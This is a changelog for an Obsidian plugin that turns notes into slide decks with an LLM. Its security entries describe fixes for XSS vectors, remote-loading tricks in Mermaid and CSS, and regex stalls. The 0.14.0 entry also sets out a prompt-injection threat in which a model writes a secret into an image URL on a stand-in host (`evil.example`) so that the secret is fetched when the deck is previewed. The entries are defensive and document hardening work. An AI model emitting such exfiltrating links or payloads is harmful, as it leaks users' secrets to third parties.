# Changelog

All notable changes to this project are documented here. Format follows [Keep a Changelog](https://keepachangelog.com/en/1.1.0/), versioning follows [SemVer](https://semver.org/).

## [Unreleased]

## [0.31.2] — 2026-12-17

### Security

- The endpoint key is only sent over https, to this device, or when the endpoint is allowed in the LLM Endpoint Manager.

## [0.31.1] — 2026-12-17

### Fixed

- `aspect: "4:3"` and quoted theme names in a deck's frontmatter take effect (deck-core 0.16.1).

## [0.31.0] — 2026-12-13

### Added

- Preview, PDF and images show the clear text for Pseudonymizer placeholders while "show clear text" is on there.

### Changed

- On iPhone and iPad the PDF export now hands over a finished PDF with one page per slide (slides as images) instead of an HTML file.

### Fixed

- An interrupted PDF or PNG export no longer leaves an empty or half-written file where the previous export was.

## [0.30.0] — 2026-12-10

### Changed

- **Mobile PDF export** goes through the share sheet (or opens in the default app where there is none) instead of writing the HTML file into your visible export folder; the file is kept in the hidden folder `.slide-deck-export`.
- The setting "Image export folder" is renamed to **Export folder**, since it takes the PDF as well. Your stored value is kept.

### Fixed

- **The desktop PDF is set in Inter like the preview.** Before, it fell back to the system font.
- **Theme files that load external resources are now left out.** A CSS file in your themes folder with an `@import` or a `url()` that points outside the slides is applied without its CSS, and the preview, the export and `slide-deck:check` say which file and line caused it.

## [0.29.1] — 2026-12-09

### Fixed

- **Exported slides can no longer smuggle a web address past the export check with a form field.** A slide with a `<form>` whose field is named like a DOM property (for example `<input name="localName">` or `name="attributes"`) hid that property from the check that removes remote addresses and links from the exported page, so a remote image or link inside could stay. The check now reads the properties directly from the element, past such fields, and removes what it finds.

## [0.29.0] — 2026-12-08

### Changed

- **Settings page:** the settings open as one overview with the sections Slide deck, Image functions, Storage, Appearance and Connection, each with a short value, instead of one long list. The folder row for hiding the themes folder in the file explorer is the shared one used by the other plugins, and your own CSS is now a shared theme row; your stored values are kept.
- **Your own CSS:** a CSS file that would load something (an `@import` or a `url()` that points outside the slides) is no longer applied in part: it is left out of the export as a whole, and the export reports which file and which line caused it.
- **Themes folder:** the folder for your own themes is now shared with the other exporters, and the setting is named "Themes folder" instead of "Theme folder" in the German interface ("Themen-Ordner" instead of "Themes-Ordner").

### Changed

- The code of the plugin moved into obsidian-kit (`src/apps/slide-deck`) and is vendored from there, including the presentation core `deck-core` 0.16.0; commands, settings, the command line actions and their parameters are unchanged.
- code-kit 0.107.0: hardened guards for exported and rendered content (CSS rules read like the browser does).

## [0.28.0] — 2026-12-05

### Added

- Commands at Obsidian's command line interface: `slide-deck:status`, `slide-deck:themes`, `slide-deck:check` (slide count and readability warnings of a note, writes nothing) and `slide-deck:set-theme` (with `dry-run`). See the README section "Command line".

### Changed

- The spacing of the AI blocks in the settings now comes from the shared building blocks (`SETTING_BODY_HOST_CSS`); the plugin's own rule `.sd-settings-host` is gone. The blocks sit a little tighter, and their dividers are inset like those of the neighbouring rows.
- obsidian-kit 0.126.0 and code-kit 0.105.0. The guard for rendered content is hardened: an element with more than 1,000 attributes is removed together with its subtree, and error answers at the command line follow the contract in every case.

### Fixed

- **Security:** `dompurify` (used by the Mermaid renderer) moves to 3.5.1 and closes two advisories (GHSA-qm7q-q8h9-jg8q, GHSA-hrxw-jjj6-2g2j).

## [0.27.0] — 2026-12-02

### Changed

- Obsidian 1.15.1 or newer is required. The settings page is drawn by Obsidian from the plugin's settings list.
- obsidian-kit 0.116.0 and code-kit 0.97.0.

## [0.26.0] — 2026-12-01

### Added

- Command **Generate presentation from current note**: runs the generation of the panel with the active note and the panel's endpoint and model. If a deck for the note already exists, it does not replace it; it asks you to choose Replace or Copy in the panel.

### Changed

- The command that opens the generation panel is now called **Open presentation generator** (it opens the panel and starts nothing); its id stays `generate-deck`, so hotkeys keep working.

### Fixed

- A new deck note is reserved before it is created (obsidian-kit 0.115.0, `createNote` with path reservation): two decks created at the same moment for the same name no longer overwrite each other. Copying a built-in theme into the themes folder twice at once (a double click) now writes two files instead of one overwriting the other.

## [0.25.0] — 2026-11-25

### Fixed

- PNG export now sets body text in the same font as the preview. Themes with the Inter stack (kami, kogane, sumi, kairo, kurenai) used to fall back to a wider substitute font in the exported image (a line 590.8 px wide in the preview came out 666.5 px in the PNG, +12.8 %), so labels could crowd bars. Preview, fit measurement and PNG now use Obsidian's own Inter. The PDF keeps the system font for now: its file policy loads fonts only from `data:` URLs.

### Changed

- Library update to code-kit 0.93.0 (was 0.91.1) for the font-face collector; obsidian-kit stays at 0.111.0.
- A generated deck note that would take an occupied name is now created through the shared kit helper: the folder is created on demand, the name passes the file-name policy (the `filename-sanitizer` plugin when installed), and a taken name still gets ` 2`, ` 3` …

## [0.24.0] — 2026-11-24

### Added

- Bar charts: a ` ```bars ``` ` code block with one `Label | Value` line per bar (optionally `| variant`) draws horizontal bars in preview, PDF and PNG, each scaled to the largest value, with the value shown as written. Numbers are read the German way (`1.234,5`, unit or `%` after the number ignored); an ambiguous `1.234` is read as 1234 and raises a slide warning, and so do a value that is not a number, a negative value and a malformed line. Themes style the classes `.sd-bars`, `.sd-bar-row`, `.sd-bar-label`, `.sd-bar-track`, `.sd-bar-fill` (width `var(--sd-bar)`), `.sd-bar-value` and `.sd-bar-<variant>` (see the theming guide). No animation yet. deck-core 0.16.0 (was 0.15.2).

### Changed

- Library update to obsidian-kit 0.108.0 and code-kit 0.88.0 (was 0.106.0 and 0.87.0). Nothing changes for users: the vendored modules gain an optional hub overflow menu (not used here) and an optional `message` on endpoint errors. The runtime-linearity tests now count as skipped instead of failed when the machine's load is above 3 per core (the library's `mitLastSchutz`); a release gate broke on such a timing flake in 0.23.0.

## [0.23.1] — 2026-11-24

### Security

- A long run of blank lines no longer stalls the check of generated decks. The Mermaid-source guard (`secondPassDeck`) went through the deck parser, whose slide-edge trim (`/\n+$/`) is quadratic on a run of line breaks with text behind it: 80,000 blank lines took 2.6 s, a 250 kB model reply made the generate step hang. Fixed in deck-core 0.15.2 (linear trim, same result for every input); the new fuzz test `tests/linear-fuzz.test.ts` guards it.

### Changed

- deck-core 0.15.2 (was 0.15.1): only the linear edge trim above.

- Library update to obsidian-kit 0.106.0 and code-kit 0.87.0 (was 0.100.0 and 0.79.1). The redaction module now also redacts an IBAN glued to a word character (`iban_DE89…`); the plugin itself only uses the secret redaction (already fixed in 0.79.1), so nothing changes in what it sends. A test pins both forms.
- The image-prompt helper uses the library's `splitList` instead of its own copy of the comma split (same result).

## [0.23.0] — 2026-11-19

### Changed

- **`deck-core` 0.15.1 (was 0.14.2).** What you notice in your decks:
  - **Spacing between paragraphs, lists, code, quotes, tables and headings now follows the theme's spacing steps.** An internal reset had cancelled it, so a list right after a paragraph (and the reverse) had no gap at all. **Slides may look fuller** (about one line of air more where a paragraph meets a list); none of the demo, regression and layout slides changed to scaling or a warning. **Your own themes:** element rules such as `p { margin-bottom: … }` or `ul { margin: … }` were neutralised before and now apply, so check your slides. A theme that copied the old reset (`.sd-slide h1,…,table { margin: 0 }`) cancels the fix for itself again; write it with `:where()`.
  - **A deck without a `#` heading reads its highest heading level as the slide title.** If your notes start at `##` (`## Title`, `### Kicker`), the slides now get the title, section, stat and cover-image looks that used to need `#`/`##`. One `#` anywhere in the deck (say `# Thanks` at the end) keeps the old reading for the whole deck; a deck with `#` looks as before. A theme that styled `h2` as the title for such decks now sees an `h1` there.
  - **The page number carries classes** `.sd-page-current`, `.sd-page-sep` and `.sd-page-total` inside `.sd-slide-pagination`, so a theme can style the current number apart from the total. The text stays "3 / 12".
  - **`![[…]]` inside inline code, code blocks and `~~~` fences stays plain text** and no longer looks for an image (and no longer warns about a missing one).
  - **`![[image|48]]` and `![[image|48x30]]` set the image size as in Obsidian**, `![[image|Alt text]]` sets the alt text; in a table cell `\|` works like `|`. A sized image sits in the text line, is not stretched to fill the slide and is not taken as the cover background.
  - **The numbers of the `agenda` and `threads` layouts now appear in the image export too** (they were missing there because the screenshot library drops `counter()` from `content`). A theme that styled `.sd-layout-agenda ol > li::before` must target `.sd-item-num` instead.
  - **In the Obsidian plugin the same size rule holds for the image lookup:** `![[image.svg|48]]` and `![[image.svg\|48]]` now load `image.svg` (the lookup used the whole reference before).
  - **The page number ("1 / 3") no longer wraps in the image export.** With its three spans the PNG export of `paginate: true` showed "1 /" and "3" on two lines; the preview and the export before showed it on one. A theme that wants the page number to wrap overrides `white-space` on `.sd-slide-pagination`.

- **Kit pins raised to `obsidian-kit` 0.100.0 and `code-kit` 0.79.1** (were 0.93.0 and 0.73.0; the CHANGELOGs of all skipped `obsidian-kit` and `code-kit` releases were read). What you notice, all in the AI settings:
  - **The "Request" section has a new row "Random seed (seed)".** You can type a value only where the backend really uses it (today Open WebUI); on LM Studio the row is shown but locked, because a seed was measured to have no effect there. Ollama, OpenAI, Anthropic and unknown servers do not take a seed. There is no default: without your entry no seed is sent.
  - **`top_p` can be set from 0.01 on Open WebUI, OpenAI, Anthropic and unknown servers** (it was 0.1 everywhere). On LM Studio and Ollama the lower bound stays 0.1: a smaller value is marked red and not saved, and a smaller value stored earlier is not sent (the family value applies, with a note in the row).
  - **In the settings, the model row below the endpoint list, set to "Automatic", belongs to the endpoint the manager really uses** (it skips switched-off, keyless and unreachable ones), not to the first one in the list. Before, choosing a model there could bind an endpoint that was not reachable. If the manager reports none, the first entry is shown as before, with its "not reachable" hint.
  - **In a narrow settings window the extra lines of an endpoint row are left-aligned** (their names stood right-aligned, offset from the switch); the rule is copied into `styles.css` as the kit asks.
  - **In the settings on Obsidian before 1.13 (the fallback tab; from 1.13 on Obsidian draws the number fields itself, unchanged), the number fields behave like Obsidian's own** (`minFontPx`, `imageScale`, `llmMaxTokens`): a value below the lower bound is no longer pulled up to it but not saved, the field keeps what you typed; an empty or unreadable field saves nothing (these fields have no default in the tab); the fields take decimals (`step="any"`).
- **Without a visible effect here:** the thinking-level row keeps its order when it gets narrow (name before word, now written down in the kit), the connection no longer drags the model row's code into the vendored set, and the Generate panel's own model row is unchanged. The kit's prompt-panel frame, `panel-accept`, the writing helpers for frontmatter and code blocks, `fences` (code blocks that start in a list, `- ` followed by a fence), `recordingTransport`, `print-css` and `file-snapshot`, and in `code-kit` the new `coded-error`, `panel-host`, `gzip-text`, `ical-duration`, `throttle-embedder` and `iban` are not vendored by this plugin, so nothing of them reaches you.
- **Without a visible effect here either:** in `obsidian-kit` 0.99.0 to 0.100.0 the prompt-panel frame (model label, buttons that stay put on a leaf change), the pseudonymizer contract and `pseudonymizeFor`/`restoreFor`, the `frontmatter` boolean values, the redline author trace and `pdf/layout`, and in `code-kit` 0.79.0 `iban`, `placeholder` and `user-regex`; this plugin does not vendor them.
- All kit pins are now `obsidian-kit` 0.100.0 and `code-kit` 0.79.1.

### Security

- **A secret directly behind a word character (`key_sk-…`, `my_AKIA…`, `x_Bearer …`) is now redacted from logs and traces** (`code-kit` 0.79.1, `redact`). Before, such a secret stayed in clear text when the AI connection masked a request or a reply; a key glued to a lowercase letter without a separator (`keysk-…`) stays unread on purpose, because it cannot be told from ordinary words like `task-…`. This plugin applies no redaction rule of its own; the fix reaches it through the vendored AI connection.

## [0.22.2] — 2026-11-18

### Fixed

- **Umlauts and other non-ASCII characters in Mermaid diagrams no longer show as mojibake** (`deck-core` 0.14.2). A label such as "geprüft" was drawn as "geprÃ¼ft" in the preview and in the PDF and image export, because the diagram text was read back byte by byte instead of as UTF-8.

## [0.22.1] — 2026-11-15

### Changed

- **The context warning in the Generate panel measures what is really sent.** It counts the characters of the system prompt (contract and rules) and of your note once, with the shared estimate of `code-kit` 0.73.0 (3.5 characters per token), and warns when that plus the answer budget (`max_tokens`) does not fit the model's context. Before, it added a flat 400 tokens and warned for any note above 30,000 characters when the endpoint did not report a context length; both are gone, so a long note with an unknown context length no longer warns, and a note that only fits with the real prompt now warns where it did not before. A context of 0 counts as unknown.
- **A frame the link guard removes stays for 250 ms as a hidden, bare skeleton** (`code-kit` 0.73.0, `leave-tree`; `obsidian-kit` 0.93.0). It stops the error box "A JavaScript error occurred in the main process" that showed for an `iframe` with an `app:`, relative or `file:` target in remote content. A check that expects `querySelector("iframe") === null` right after the pass waits 250 ms or counts `onRemoved`.
- The copy button of the thinking block comes from the shared `copy-button` of `obsidian-kit` 0.93.0 (a larger touch area on the phone); the look is the same. All kit pins are now `obsidian-kit` 0.93.0 and `code-kit` 0.73.0.

## [0.22.0] — 2026-11-14

### Changed

- **The model row of the Generate panel lists the models of all your endpoints, grouped by endpoint** (`obsidian-kit` 0.89.0: `model-bar`, `llm-connection`, `endpoint-source`, `endpoint-plumbing` and `thinking-control` only; the other kit pins stay). Picking a model under another endpoint switches the endpoint for this plugin and keeps your other plugins' choice. "Automatic" shows the endpoint and its default model; an endpoint that does not answer keeps its group with a disabled entry instead of vanishing; "Manage endpoints …" opens the endpoint manager. The row has no visible label any more (it is the row's accessible name) and stays on one line; the thinking control in it is now always a drop-down with the levels of the model (it was a button), and the level shrinks to its symbol when the panel is narrow.
- **The model row and the model choice name and bind the endpoint the manager really uses** (before: the first enabled one, even when it was not reachable). A model choice while an endpoint is switched off or deleted now applies to the automatically chosen endpoint.

## [0.21.0] — 2026-11-12

### Changed

- **The Desktop PDF export saves the file directly, without the print dialog.** The Export to PDF command writes `<export folder>/<note name>.pdf` (the same folder as the image export), one page per slide at the slide size (1280×720 px, 960×540 pt in the file), through the kit's print module (`obsidian-kit` 0.82.2, `print-to-pdf`). If saving fails, the system print dialog opens as before and a notice says why. Mobile is unchanged.
- **Vendored the kit's request section and connection at `obsidian-kit` 0.84.0** (`request-section`, `llm-connection`, `llm-connection-strings`; with `sampling-profiles` from `code-kit` 0.66.0; the pins of the other modules stay). What you notice: the thinking level list now follows the chosen model (Claude shows the levels it supports, `xhigh` and `max` exist; gpt-oss offers `minimal`, `low`, `medium`, `high`). A stored "off" on gpt-oss still goes out as `minimal`, as before. Internally the Generate panel reads the transport of the endpoint from the kit (`source().transport`) instead of keeping its own copy.

### Fixed

- **Opening the Generate panel asks the endpoint for the model's context limit once, not three times.** The answer is kept per endpoint and model until the endpoint is resolved again; changing the model still asks again.

## [0.20.2] — 2026-11-11

### Changed

- **The status line of the Generate panel ("Checking …", "Connected", "Not reachable") is now the kit's status indicator** (`obsidian-kit` 0.76.0, `status-indicator` only; the kit pin of the other modules stays). Same icons and colours as before, one line that reads as a whole: the icon, then the text, and the whole line carries the text as its accessible label (before, only the icon was labelled). The spinner while checking now stands still under "reduce motion" instead of turning at a third of the speed.

### Fixed

- **When the model's first answer is unusable, the second try no longer sends an empty assistant message.** An empty answer used to be sent back as an empty "assistant" turn, which some endpoints refuse; now only the question follows. The follow-up wording also changed to the kit's (`code-kit` 0.47.0, `answer-retry`): "Your previous answer was not valid: …" followed by the instruction to output only the deck markdown. What stays: one retry at most, a server error is never retried, an answer cut off at the token limit is retried like any other, and the echo of the bad answer is still cut at 2000 characters.

## [0.20.1] — 2026-10-26

### Changed

- **Vendored `obsidian-kit` 0.72.0 (was 0.70.0) and `code-kit` 0.38.0 (was 0.37.5).** What you notice in the Generate panel: a link the guard cut in the streamed answer (`javascript:…`, an Obsidian link when those are off) now looks like text, without colour, underline, pointer and arrow, instead of looking like a link that does nothing (links with a target stay as they are); the thinking button is readable when it is locked because the model always thinks (contrast 1.8:1 light and 2.3:1 dark before, 4.4:1 and 5.5:1 now); with a Claude model and thinking off the button's tooltip names the reason once instead of adding a second sentence. The other changes of these kit releases (the new `onRefreshed` option of the model row, a Live-Indexer fix and `detectEol` in code-kit, a quieter linear-time test probe, the Anthropic wire moving into code-kit) touch modules this plugin does not use or have no visible effect here.

### Fixed

- **The Generate panel's hint and theme fields no longer run off the right edge in a narrow sidebar.** At a sidebar width of 280 px the hint field stuck out by 34 px and the theme drop-down by 106 px; the rows now wrap and the fields shrink to the width of the panel. In a wide sidebar nothing changes.
- **A Claude entry whose manager row names another backend no longer loses its context limit.** The Generate panel decided "Claude" from the backend field of the endpoint; it now reads the transport, so the note-length warning uses the model's real limit from the Models API instead of the 30,000-character guess.

## [0.20.0] — 2026-10-25

### Added

- **The Generate tab has a model row** (the kit's `buildModelBar`): a dropdown with the models of the active endpoint, *Automatic*, a refresh button, "Other endpoint …" (opens the endpoint manager when it is installed) and the thinking toggle in the same row. The model you pick there is the same choice as in the settings (it is no longer lost when the tab closes), the thinking toggle sets the level of the "creative" mode, and a change recalculates the context warning because the limit belongs to the model. The row is locked while another run is active. For a Claude endpoint the toggle reads "Thinking: lowest level" with the reason as tooltip.

### Changed

- **The context warning knows the limit of a Claude model.** The Generate tab asked the Models API with a Bearer header and found nothing, so every note over 30,000 characters warned "vs ?" for Claude. It now reads `max_input_tokens` from `GET /v1/models` (with `x-api-key`) and warns only when the note really exceeds that limit; endpoints that report nothing keep the 30,000-character rule.
- **The free-text model field of the Generate tab is gone.** Without a model list the row offers *Automatic* and the saved model; a model name is typed in the endpoint row of the settings. The unused message "Set a model in the AI settings or pick one above." is removed.
- **Kit pin raised to obsidian-kit 0.70.0 and code-kit 0.37.5.** Nothing else changes for this plugin: the link guard, the chat window changes and the new input helpers are not used here, `model-context` gets its Anthropic branch (used by the context limit below), and `llm.models()` now reports `onResolved` only on a change.
- **The "Thinking test" row is hidden for Claude endpoints.** The test asks whether a model thinks although thinking is switched off; on Claude there is no "off" (the plugin sends the lowest effort), and thinking text in the result is no fault of the server there, so the question has no object. The row is shown for every other endpoint. It follows a change of the endpoint while the settings are open.

### Fixed

- **The settings tab rebuilds every time it is opened, not only the first time.** The hook that refreshes the "Last request" section and the deviations on opening was removed again in `hide()`, but Obsidian 1.14 calls `renderTab()` (not `display()`) when a tab opens, so after the first close the tab showed an older state. The hook is now removed when the plugin unloads.

### Security

- **The mobile PDF export now sets a Content-Security-Policy in the HTML file it writes.** On a phone the export writes the deck as a loose HTML file into the export folder and hands it to the system, without the sandbox the desktop print path uses. Markdown notes are rendered with raw HTML allowed and nothing is stripped, so a `<script>`, an `onerror` handler, a `javascript:` link or an `<iframe>` in a note (for example one pasted from the web) ended up in that file and ran when it was opened (measured: all four patterns are in the written file, and all four run without the policy). The file now carries `default-src 'none'`, which blocks scripts, frames and connections; styles, `data:` images and fonts, KaTeX and Mermaid diagrams are unaffected, and images from `https:` addresses still load (a deck of your own may show them), while `http:` images no longer do in this file. The desktop export and the preview are unchanged.

## [0.19.0] — 2026-10-24

### Security

- **Two libraries that render the slides are updated to close published advisories:** DOMPurify 3.4.16 → 3.4.17 (the sanitiser; advisories on `SAFE_FOR_TEMPLATES`, `IN_PLACE` hooks and SMIL `href` handling) and markdown-it to the current 14.x release (quadratic-time rendering of inline HTML and of a multi-line link reference definition, which a crafted note could use to stall Obsidian). The slides look the same; the unit, smoke and bundle checks pass with the new versions.

### Added

- **Claude can be used as an endpoint of the LLM Endpoint Manager for "Generate presentation from note".** With the manager installed and a Claude API endpoint set up there, the generation works with it like with any other endpoint (native Messages API). Claude takes no temperature, so none is sent, and "thinking off" means the lowest effort. The content of the note then goes to Anthropic instead of a local server.

### Changed

- **README, SECURITY.md and the German README now say what "no network access" left out:** rendering and export are local, but "Generate presentation from note" sends the note's text to the endpoint you configured (a hosted provider or Claude included).

- **Claude models count as image-capable and as thinking models without an off switch** wherever the plugin guesses a model's abilities from its name (code-kit 0.33.0); where "off" is not possible the thinking button reads "Thinking: lowest level" (obsidian-kit 0.63.0, already in 0.18.0).
- Kit pin `obsidian-kit` 0.63.0 → 0.69.1 and `code-kit` 0.31.0 → 0.36.0. Nothing else changes for this plugin: the new endpoint role "search only" (code-kit 0.36.0) and the new Kit modules (model bar, chat window, crop, text socket, redline) are not used here; the thinking block is built through a shared routine without a visible difference (obsidian-kit 0.65.0).

## [0.18.0] — 2026-10-18

### Changed

- **The thinking block in the Generate tab has a copy button.** It copies the model's thinking as plain text; it appears once the block has text, stays usable after the answer ends, and clicking it does not fold the block. Long unbroken lines in the streaming answer now wrap instead of being cut off at the right edge.
- **With LM Studio, whether a model thinks or reads images now comes from the model's own metadata instead of only its name.**  A model whose name gave no hint is no longer treated as text-only.
- **The request section of the settings warns before a request would load another model in LM Studio.** If the model you send is not loaded but others are, a line names the loaded ones: the request loads it on demand and can unload a running one ("Model unloaded.").
- **At the note "Model family recognized", a button "Set family in the manager" opens the LLM Endpoint Manager settings.**
- **A connection type the plugin does not support (for example the manager's Claude API endpoint) is now reported as such**, instead of as a general configuration error.

## [0.17.2] — 2026-10-16

### Fixed

- **The Generate tab notices an endpoint you set up later.** Before, the tab looked up the endpoint once when it opened, so after you added or changed an endpoint it kept saying "No endpoint reachable" with the Generate button disabled until you closed and reopened the Slide Deck pane. It now looks again each time you switch back to the tab.

### Changed

- **Gemma 4 no longer shows its thinking as the deck text.** With Gemma 4 in LM Studio the thinking used to appear in the Generate tab's answer area; it now goes into the collapsible thinking block and the answer area shows only the deck being written.
- **Gemma 4 on LM Studio cannot be switched off completely.** "Thinking: off" sends the lowest level there, because LM Studio ignores "none" for this model; the model still thinks a little (a few tokens, a little time).
- **A model backend or family this version does not know yet** no longer breaks the request; it is sent as unknown.
- **README:** a new picture shows the three Traces layouts `agenda`, `threads` and `closing` side by side (taken with `npm run shots -- layouts-traces`, embedded in the English and German README).
- **Embedded images:** a file whose extension is not one of png, jpg, jpeg, gif, webp or svg is no longer read as an image (before, an extension such as `constructor` passed the check by accident). Behaviour of the shared kit pins taken with the update: obsidian-kit 0.60.1 and code-kit 0.27.1 (from 0.59.1 and 0.24.0); the data-URL and Base64 code now comes from the kit (`data-url`), and a broken Base64 value in a Mermaid fence or an exported slide now fails with an error instead of decoding garbage. The other changes in 0.60.0, 0.60.1, 0.25.0, 0.26.0, 0.27.0 and 0.27.1 (tool-provider contract, share export, plugin-id check, local time stamps, slugs, sizes, secret value, byte tokens, Lua-port exports) do not change what this plugin shows; the list of dropped request settings (`sanitizeRequestSettings`) is now sorted, which only changes the order of that hint.

## [0.17.1] — 2026-10-12

### Fixed

- **Generate panel, streamed answer:** the answer now follows to the end past paragraph breaks and other multi-line pieces, as long as you are at the bottom. Before, the area stopped following at the first blank line of the streamed deck (measured: with blank lines in the answer the distance to the end grew to 1,385 px; without them the area followed). If you scroll up while the answer streams, it still does not pull you back down. (obsidian-kit 0.59.0.)

### Changed

- **Settings, endpoint list:** the "move up" and "remove endpoint" buttons stay together, the address and the model ID stay fully visible at normal widths; in a narrow window the block of model and buttons moves as a whole to a second row (obsidian-kit 0.59.0 and 0.59.1).
- **Settings, section "Request":** for an endpoint whose model family is not known yet, it now says "not detected yet" with a note that this is normal for a freshly entered endpoint (and that the LLM Endpoint Manager keeps family and backend) instead of "unknown" (obsidian-kit 0.59.0).
- Kit pins raised to obsidian-kit 0.59.1 / code-kit 0.24.0 (from 0.56.0 / 0.23.0 at the last release); the stream-area CSS copy in `styles.css` is unchanged since 0.43.0. The other kit changes since 0.56.0 (`fetchEndpointContext`, `pruefeLinearFuzz`, embedding rows without "server picks", `classifyShortcutFailure`) touch modules this plugin does not use or only tests. The stored endpoint choice in `data.json` is cleaned by the kit's shared `sanitizeChoice` instead of a local copy (identical result: only non-empty strings survive), so nothing changes for you.
- The plugin's test double for the Obsidian API is now the kit's shared mock (tests only; no effect on the plugin).

## [0.17.0] — 2026-10-12

### Added

- **The endpoint list shows the context length of each row's model** (obsidian-kit 0.56.0): under a reachable row with a model it reads "Context: loaded N · max M tokens" (only "max M" when the model is not loaded, nothing when the server does not report a number), in English and German. It comes back after the *Model* row went away in 0.16.0; the lookup uses the row's API key and gives up after 5 seconds per attempt.
- **The empty option in the model dropdown of an endpoint row reads "— (server picks)"** (German: "— (Server wählt)") instead of "global model (none set)", which was a leftover of the global model removed in 0.16.0. Choosing it clears the row's model and the server uses the one it has loaded.

### Changed

- **The context-length check in the generation dialog times out after 5 seconds per attempt** (code-kit 0.23.0). Before, a server that accepted the connection and never answered held the warning line open indefinitely. A 2xx answer counts now, not only exactly 200.
- **Status tooltips of an endpoint use the kit's wording** (obsidian-kit 0.56.0). English: "Timeout — network unreachable …" instead of "Timed out — …", and "Responds, but is not an OpenAI-compatible endpoint — wrong path/service?" instead of "Answers, but … wrong path or service?". German is unchanged.
- **Long or degenerate answers no longer slow the streaming area down** (obsidian-kit 0.54.0/0.55.0): the guard that keeps remote images out of the answer checks only what changed instead of the whole answer on every update (100 KB of streamed text: 3.2 s → 1.3 s), and a few more loading cases (`video poster`, SVG `feImage`) are caught; closing the area while a block is still rendering no longer cuts off its last pass.
- **A model answer made of tens of thousands of unclosed `<think>` tags no longer freezes the plugin** (code-kit 0.22.0): the removal of thinking blocks in the response check is linear now (50 000 tags: 5.0 s → under 1 ms).

## [0.16.0] — 2026-10-11

### Changed

- **The global *Model* setting is gone; each endpoint row carries its own model.** An existing value moves once into the rows that had none (a row you cleared yourself stays empty afterwards). The separate *Model* row of the settings tab disappears with it, and so do its *Load models* button and the max-context hint: pick the model in the endpoint row, and in the generation dialog.
- **Masking of secrets in notes catches more `Bearer` tokens (code-kit 0.21.0).** Tokens of eight characters or more are masked, regardless of case and including `=` in the token; plain prose such as "Bearer authentication" in a note is therefore sent to the model as `Bearer [redacted-token]` and restored in the answer.

### Fixed

- **Generated decks keep only the deck's own frontmatter keys** (`theme`, `aspect`, `minFontPx`, `header`, `footer`, `paginate`, `sender`, `modifiers`). A model that writes `banner:`, `cover:`, `image:`, `cover-image:` or `og:image:` into the frontmatter no longer makes Obsidian load that value as an image through third-party plugins (deck-core 0.14.1).

## [0.15.2] — 2026-10-10

### Changed

- **Mermaid diagrams are now judged by the shared kit rule (`mermaidLoadsRemote`, code-kit 0.20.0)** instead of a plugin-own copy. A diagram becomes plain text (the slide is saved as text) when its code can load something. Stricter than before: HTML attributes that load (`src=`, `srcset=` and similar) anywhere in a label, and a scheme without `//` (`http:foo`) anywhere in a label. Looser than before: `img: "data:…"` of any type is local (it never touches the network); before, only `data:image/` was. Unchanged: `A@{ img: "https://…" }`, `url(…)`, `@import`, `//`, comments and backslashes still count. Diagrams the model writes with such a label are saved as text; diagrams you write yourself are not affected.
- Kit pin: code-kit 0.20.0 (was 0.18.0). Besides the Mermaid rule, `url(url(…))` and `image-set(image-set(…))` are removed as a whole even with a local target, and line endings are read as CommonMark reads them.

### Fixed

- A remote image behind a reference definition with a line break (`![x][a b]` plus `[a⏎b]: https://…`, or a target after a lone carriage return) is neutralized in a generated deck; so are Mermaid diagrams that would load remote images, already by the first check.

## [0.15.1] — 2026-10-10

### Fixed

- A crafted Mermaid block in a generated deck could freeze Obsidian while the deck was being generated: the check for remote sources in Mermaid code backtracked exponentially on a long run of CSS comments. The check is now linear; a CSS comment (`/*`) in Mermaid code counts as a finding by itself (Mermaid comments with `%%`), so the slide is saved as text.

## [0.15.0] — 2026-10-10

### Security

- **Decks the model generates now go through a second check before they are saved.** The first check reads the answer as text and can never be fully tight. The second one renders each slide the way the preview does (region by region, in an inert document that loads nothing) and removes everything a browser would fetch without a click. A slide where it still finds a remote source is **saved as plain text** (images become text, `<` becomes `&lt;`); the other slides stay as they are, and a notice names the slide numbers. Mermaid diagrams whose source contains `//`, `url(` or `@import` (for example `A@{ img: "https://…" }`, which Mermaid loads by itself) are treated the same way. If a remote source survives even that, the deck is **not saved** and a notice says so. Slides with styles that load images through CSS (`style="background:url(…)"`, `<style>`) are also saved as text, even when the target is a local file; put images in `![[…]]` or `![](…)` instead. Decks you write yourself are not affected: remote images in them keep loading in the preview and the reading view.

### Changed

- Kit pin: code-kit 0.18.0 (adds the DOM check; `effectiveModel` is gone from it, this plugin did not use it).
- README: `settings.png` shows the current endpoint list and *Request* section.

## [0.14.0] — 2026-10-09

### Security

- Dependencies: `katex` 0.19.0 (advisory GHSA-238p-pmpm-9mq7, low), also forced for the copies that `mermaid` and `@vscode/markdown-it-katex` bring along. Formulas and Mermaid diagrams render as before.
- **A generated deck can no longer load remote resources.** Because secrets in your note are now replaced by placeholders on the way to the model and put back into the answer, a prompt-injected model could write a placeholder into an image URL (`![x](https://evil.example/?d=…)`), a raw `<img src=…>` or a CSS `url(…)` and have the secret fetched as soon as the deck is previewed or the note is opened. The plugin now defuses remote sources in the model's answer before the note is written: remote Markdown images, raw `<img>`/`<iframe>`/… with a remote `src`, `url(http…)` in `style`, and the code-block processors `dataview`, `dataviewjs` and `js-engine`. Fences (code, Mermaid, image slots), layout directives, `![[…]]` embeds, `data:` images and relative paths stay. Limits, stated plainly: this is a **text-layer** defence, not a guarantee; clickable links stay (a click is a deliberate act); a remote image you wrote into a note yourself is not touched, only the model's answer. A DOM-based layer is planned.

### Changed

- **The whole LLM connection now comes from the Kit** (`createLlmConnection`, obsidian-kit 0.51.2 / code-kit 0.15.0): endpoint source, endpoint list, request parameters, the chat client with its deadlines, and the response check. The plugin's own resolver, client factory, backend-probe cache and deviation texts are gone. Visible consequences:
  - **API keys move into Obsidian's secret storage.** A key you entered in the endpoint list is no longer written to `data.json`; existing plain-text keys are moved on first start (or when the endpoint is first resolved). The Keychain entries show under *Settings → Keychain*. **Obsidian 1.11.4 or newer is now required** (`minAppVersion` was 1.8.7).
  - **Secrets in your note no longer leave your machine in clear text.** Private keys, bearer tokens and API keys in the note are replaced by placeholders before the text goes to the model; the generated deck gets the originals back. The *Request* section's "last request" shows what was actually sent.
  - **The endpoint section, the endpoint list and the *Request* section use the Kit wording**: "Test connection", "Try this endpoint first", "Refresh models", "Timed out — network unreachable.", "Not reachable — {reason}". Order in the tab: endpoints and request, then the model, the token budget and the thinking test.
  - **A saved choice of an endpoint or model in the LLM Endpoint Manager only counts while the manager is installed.** Without it the local list and its model always apply (a stale manager choice could override the local model before).
  - **A model typed into the generate panel still goes out as typed**; the family and sampling profile follow that model.
  - The deviation notice (the model thought although thinking is off, an empty answer because thinking used the token budget, …) now has the Kit wording.
  - The generate panel shows reachable / not reachable only; the finer diagnosis (key refused, wrong path) stays on the endpoint row in the settings.
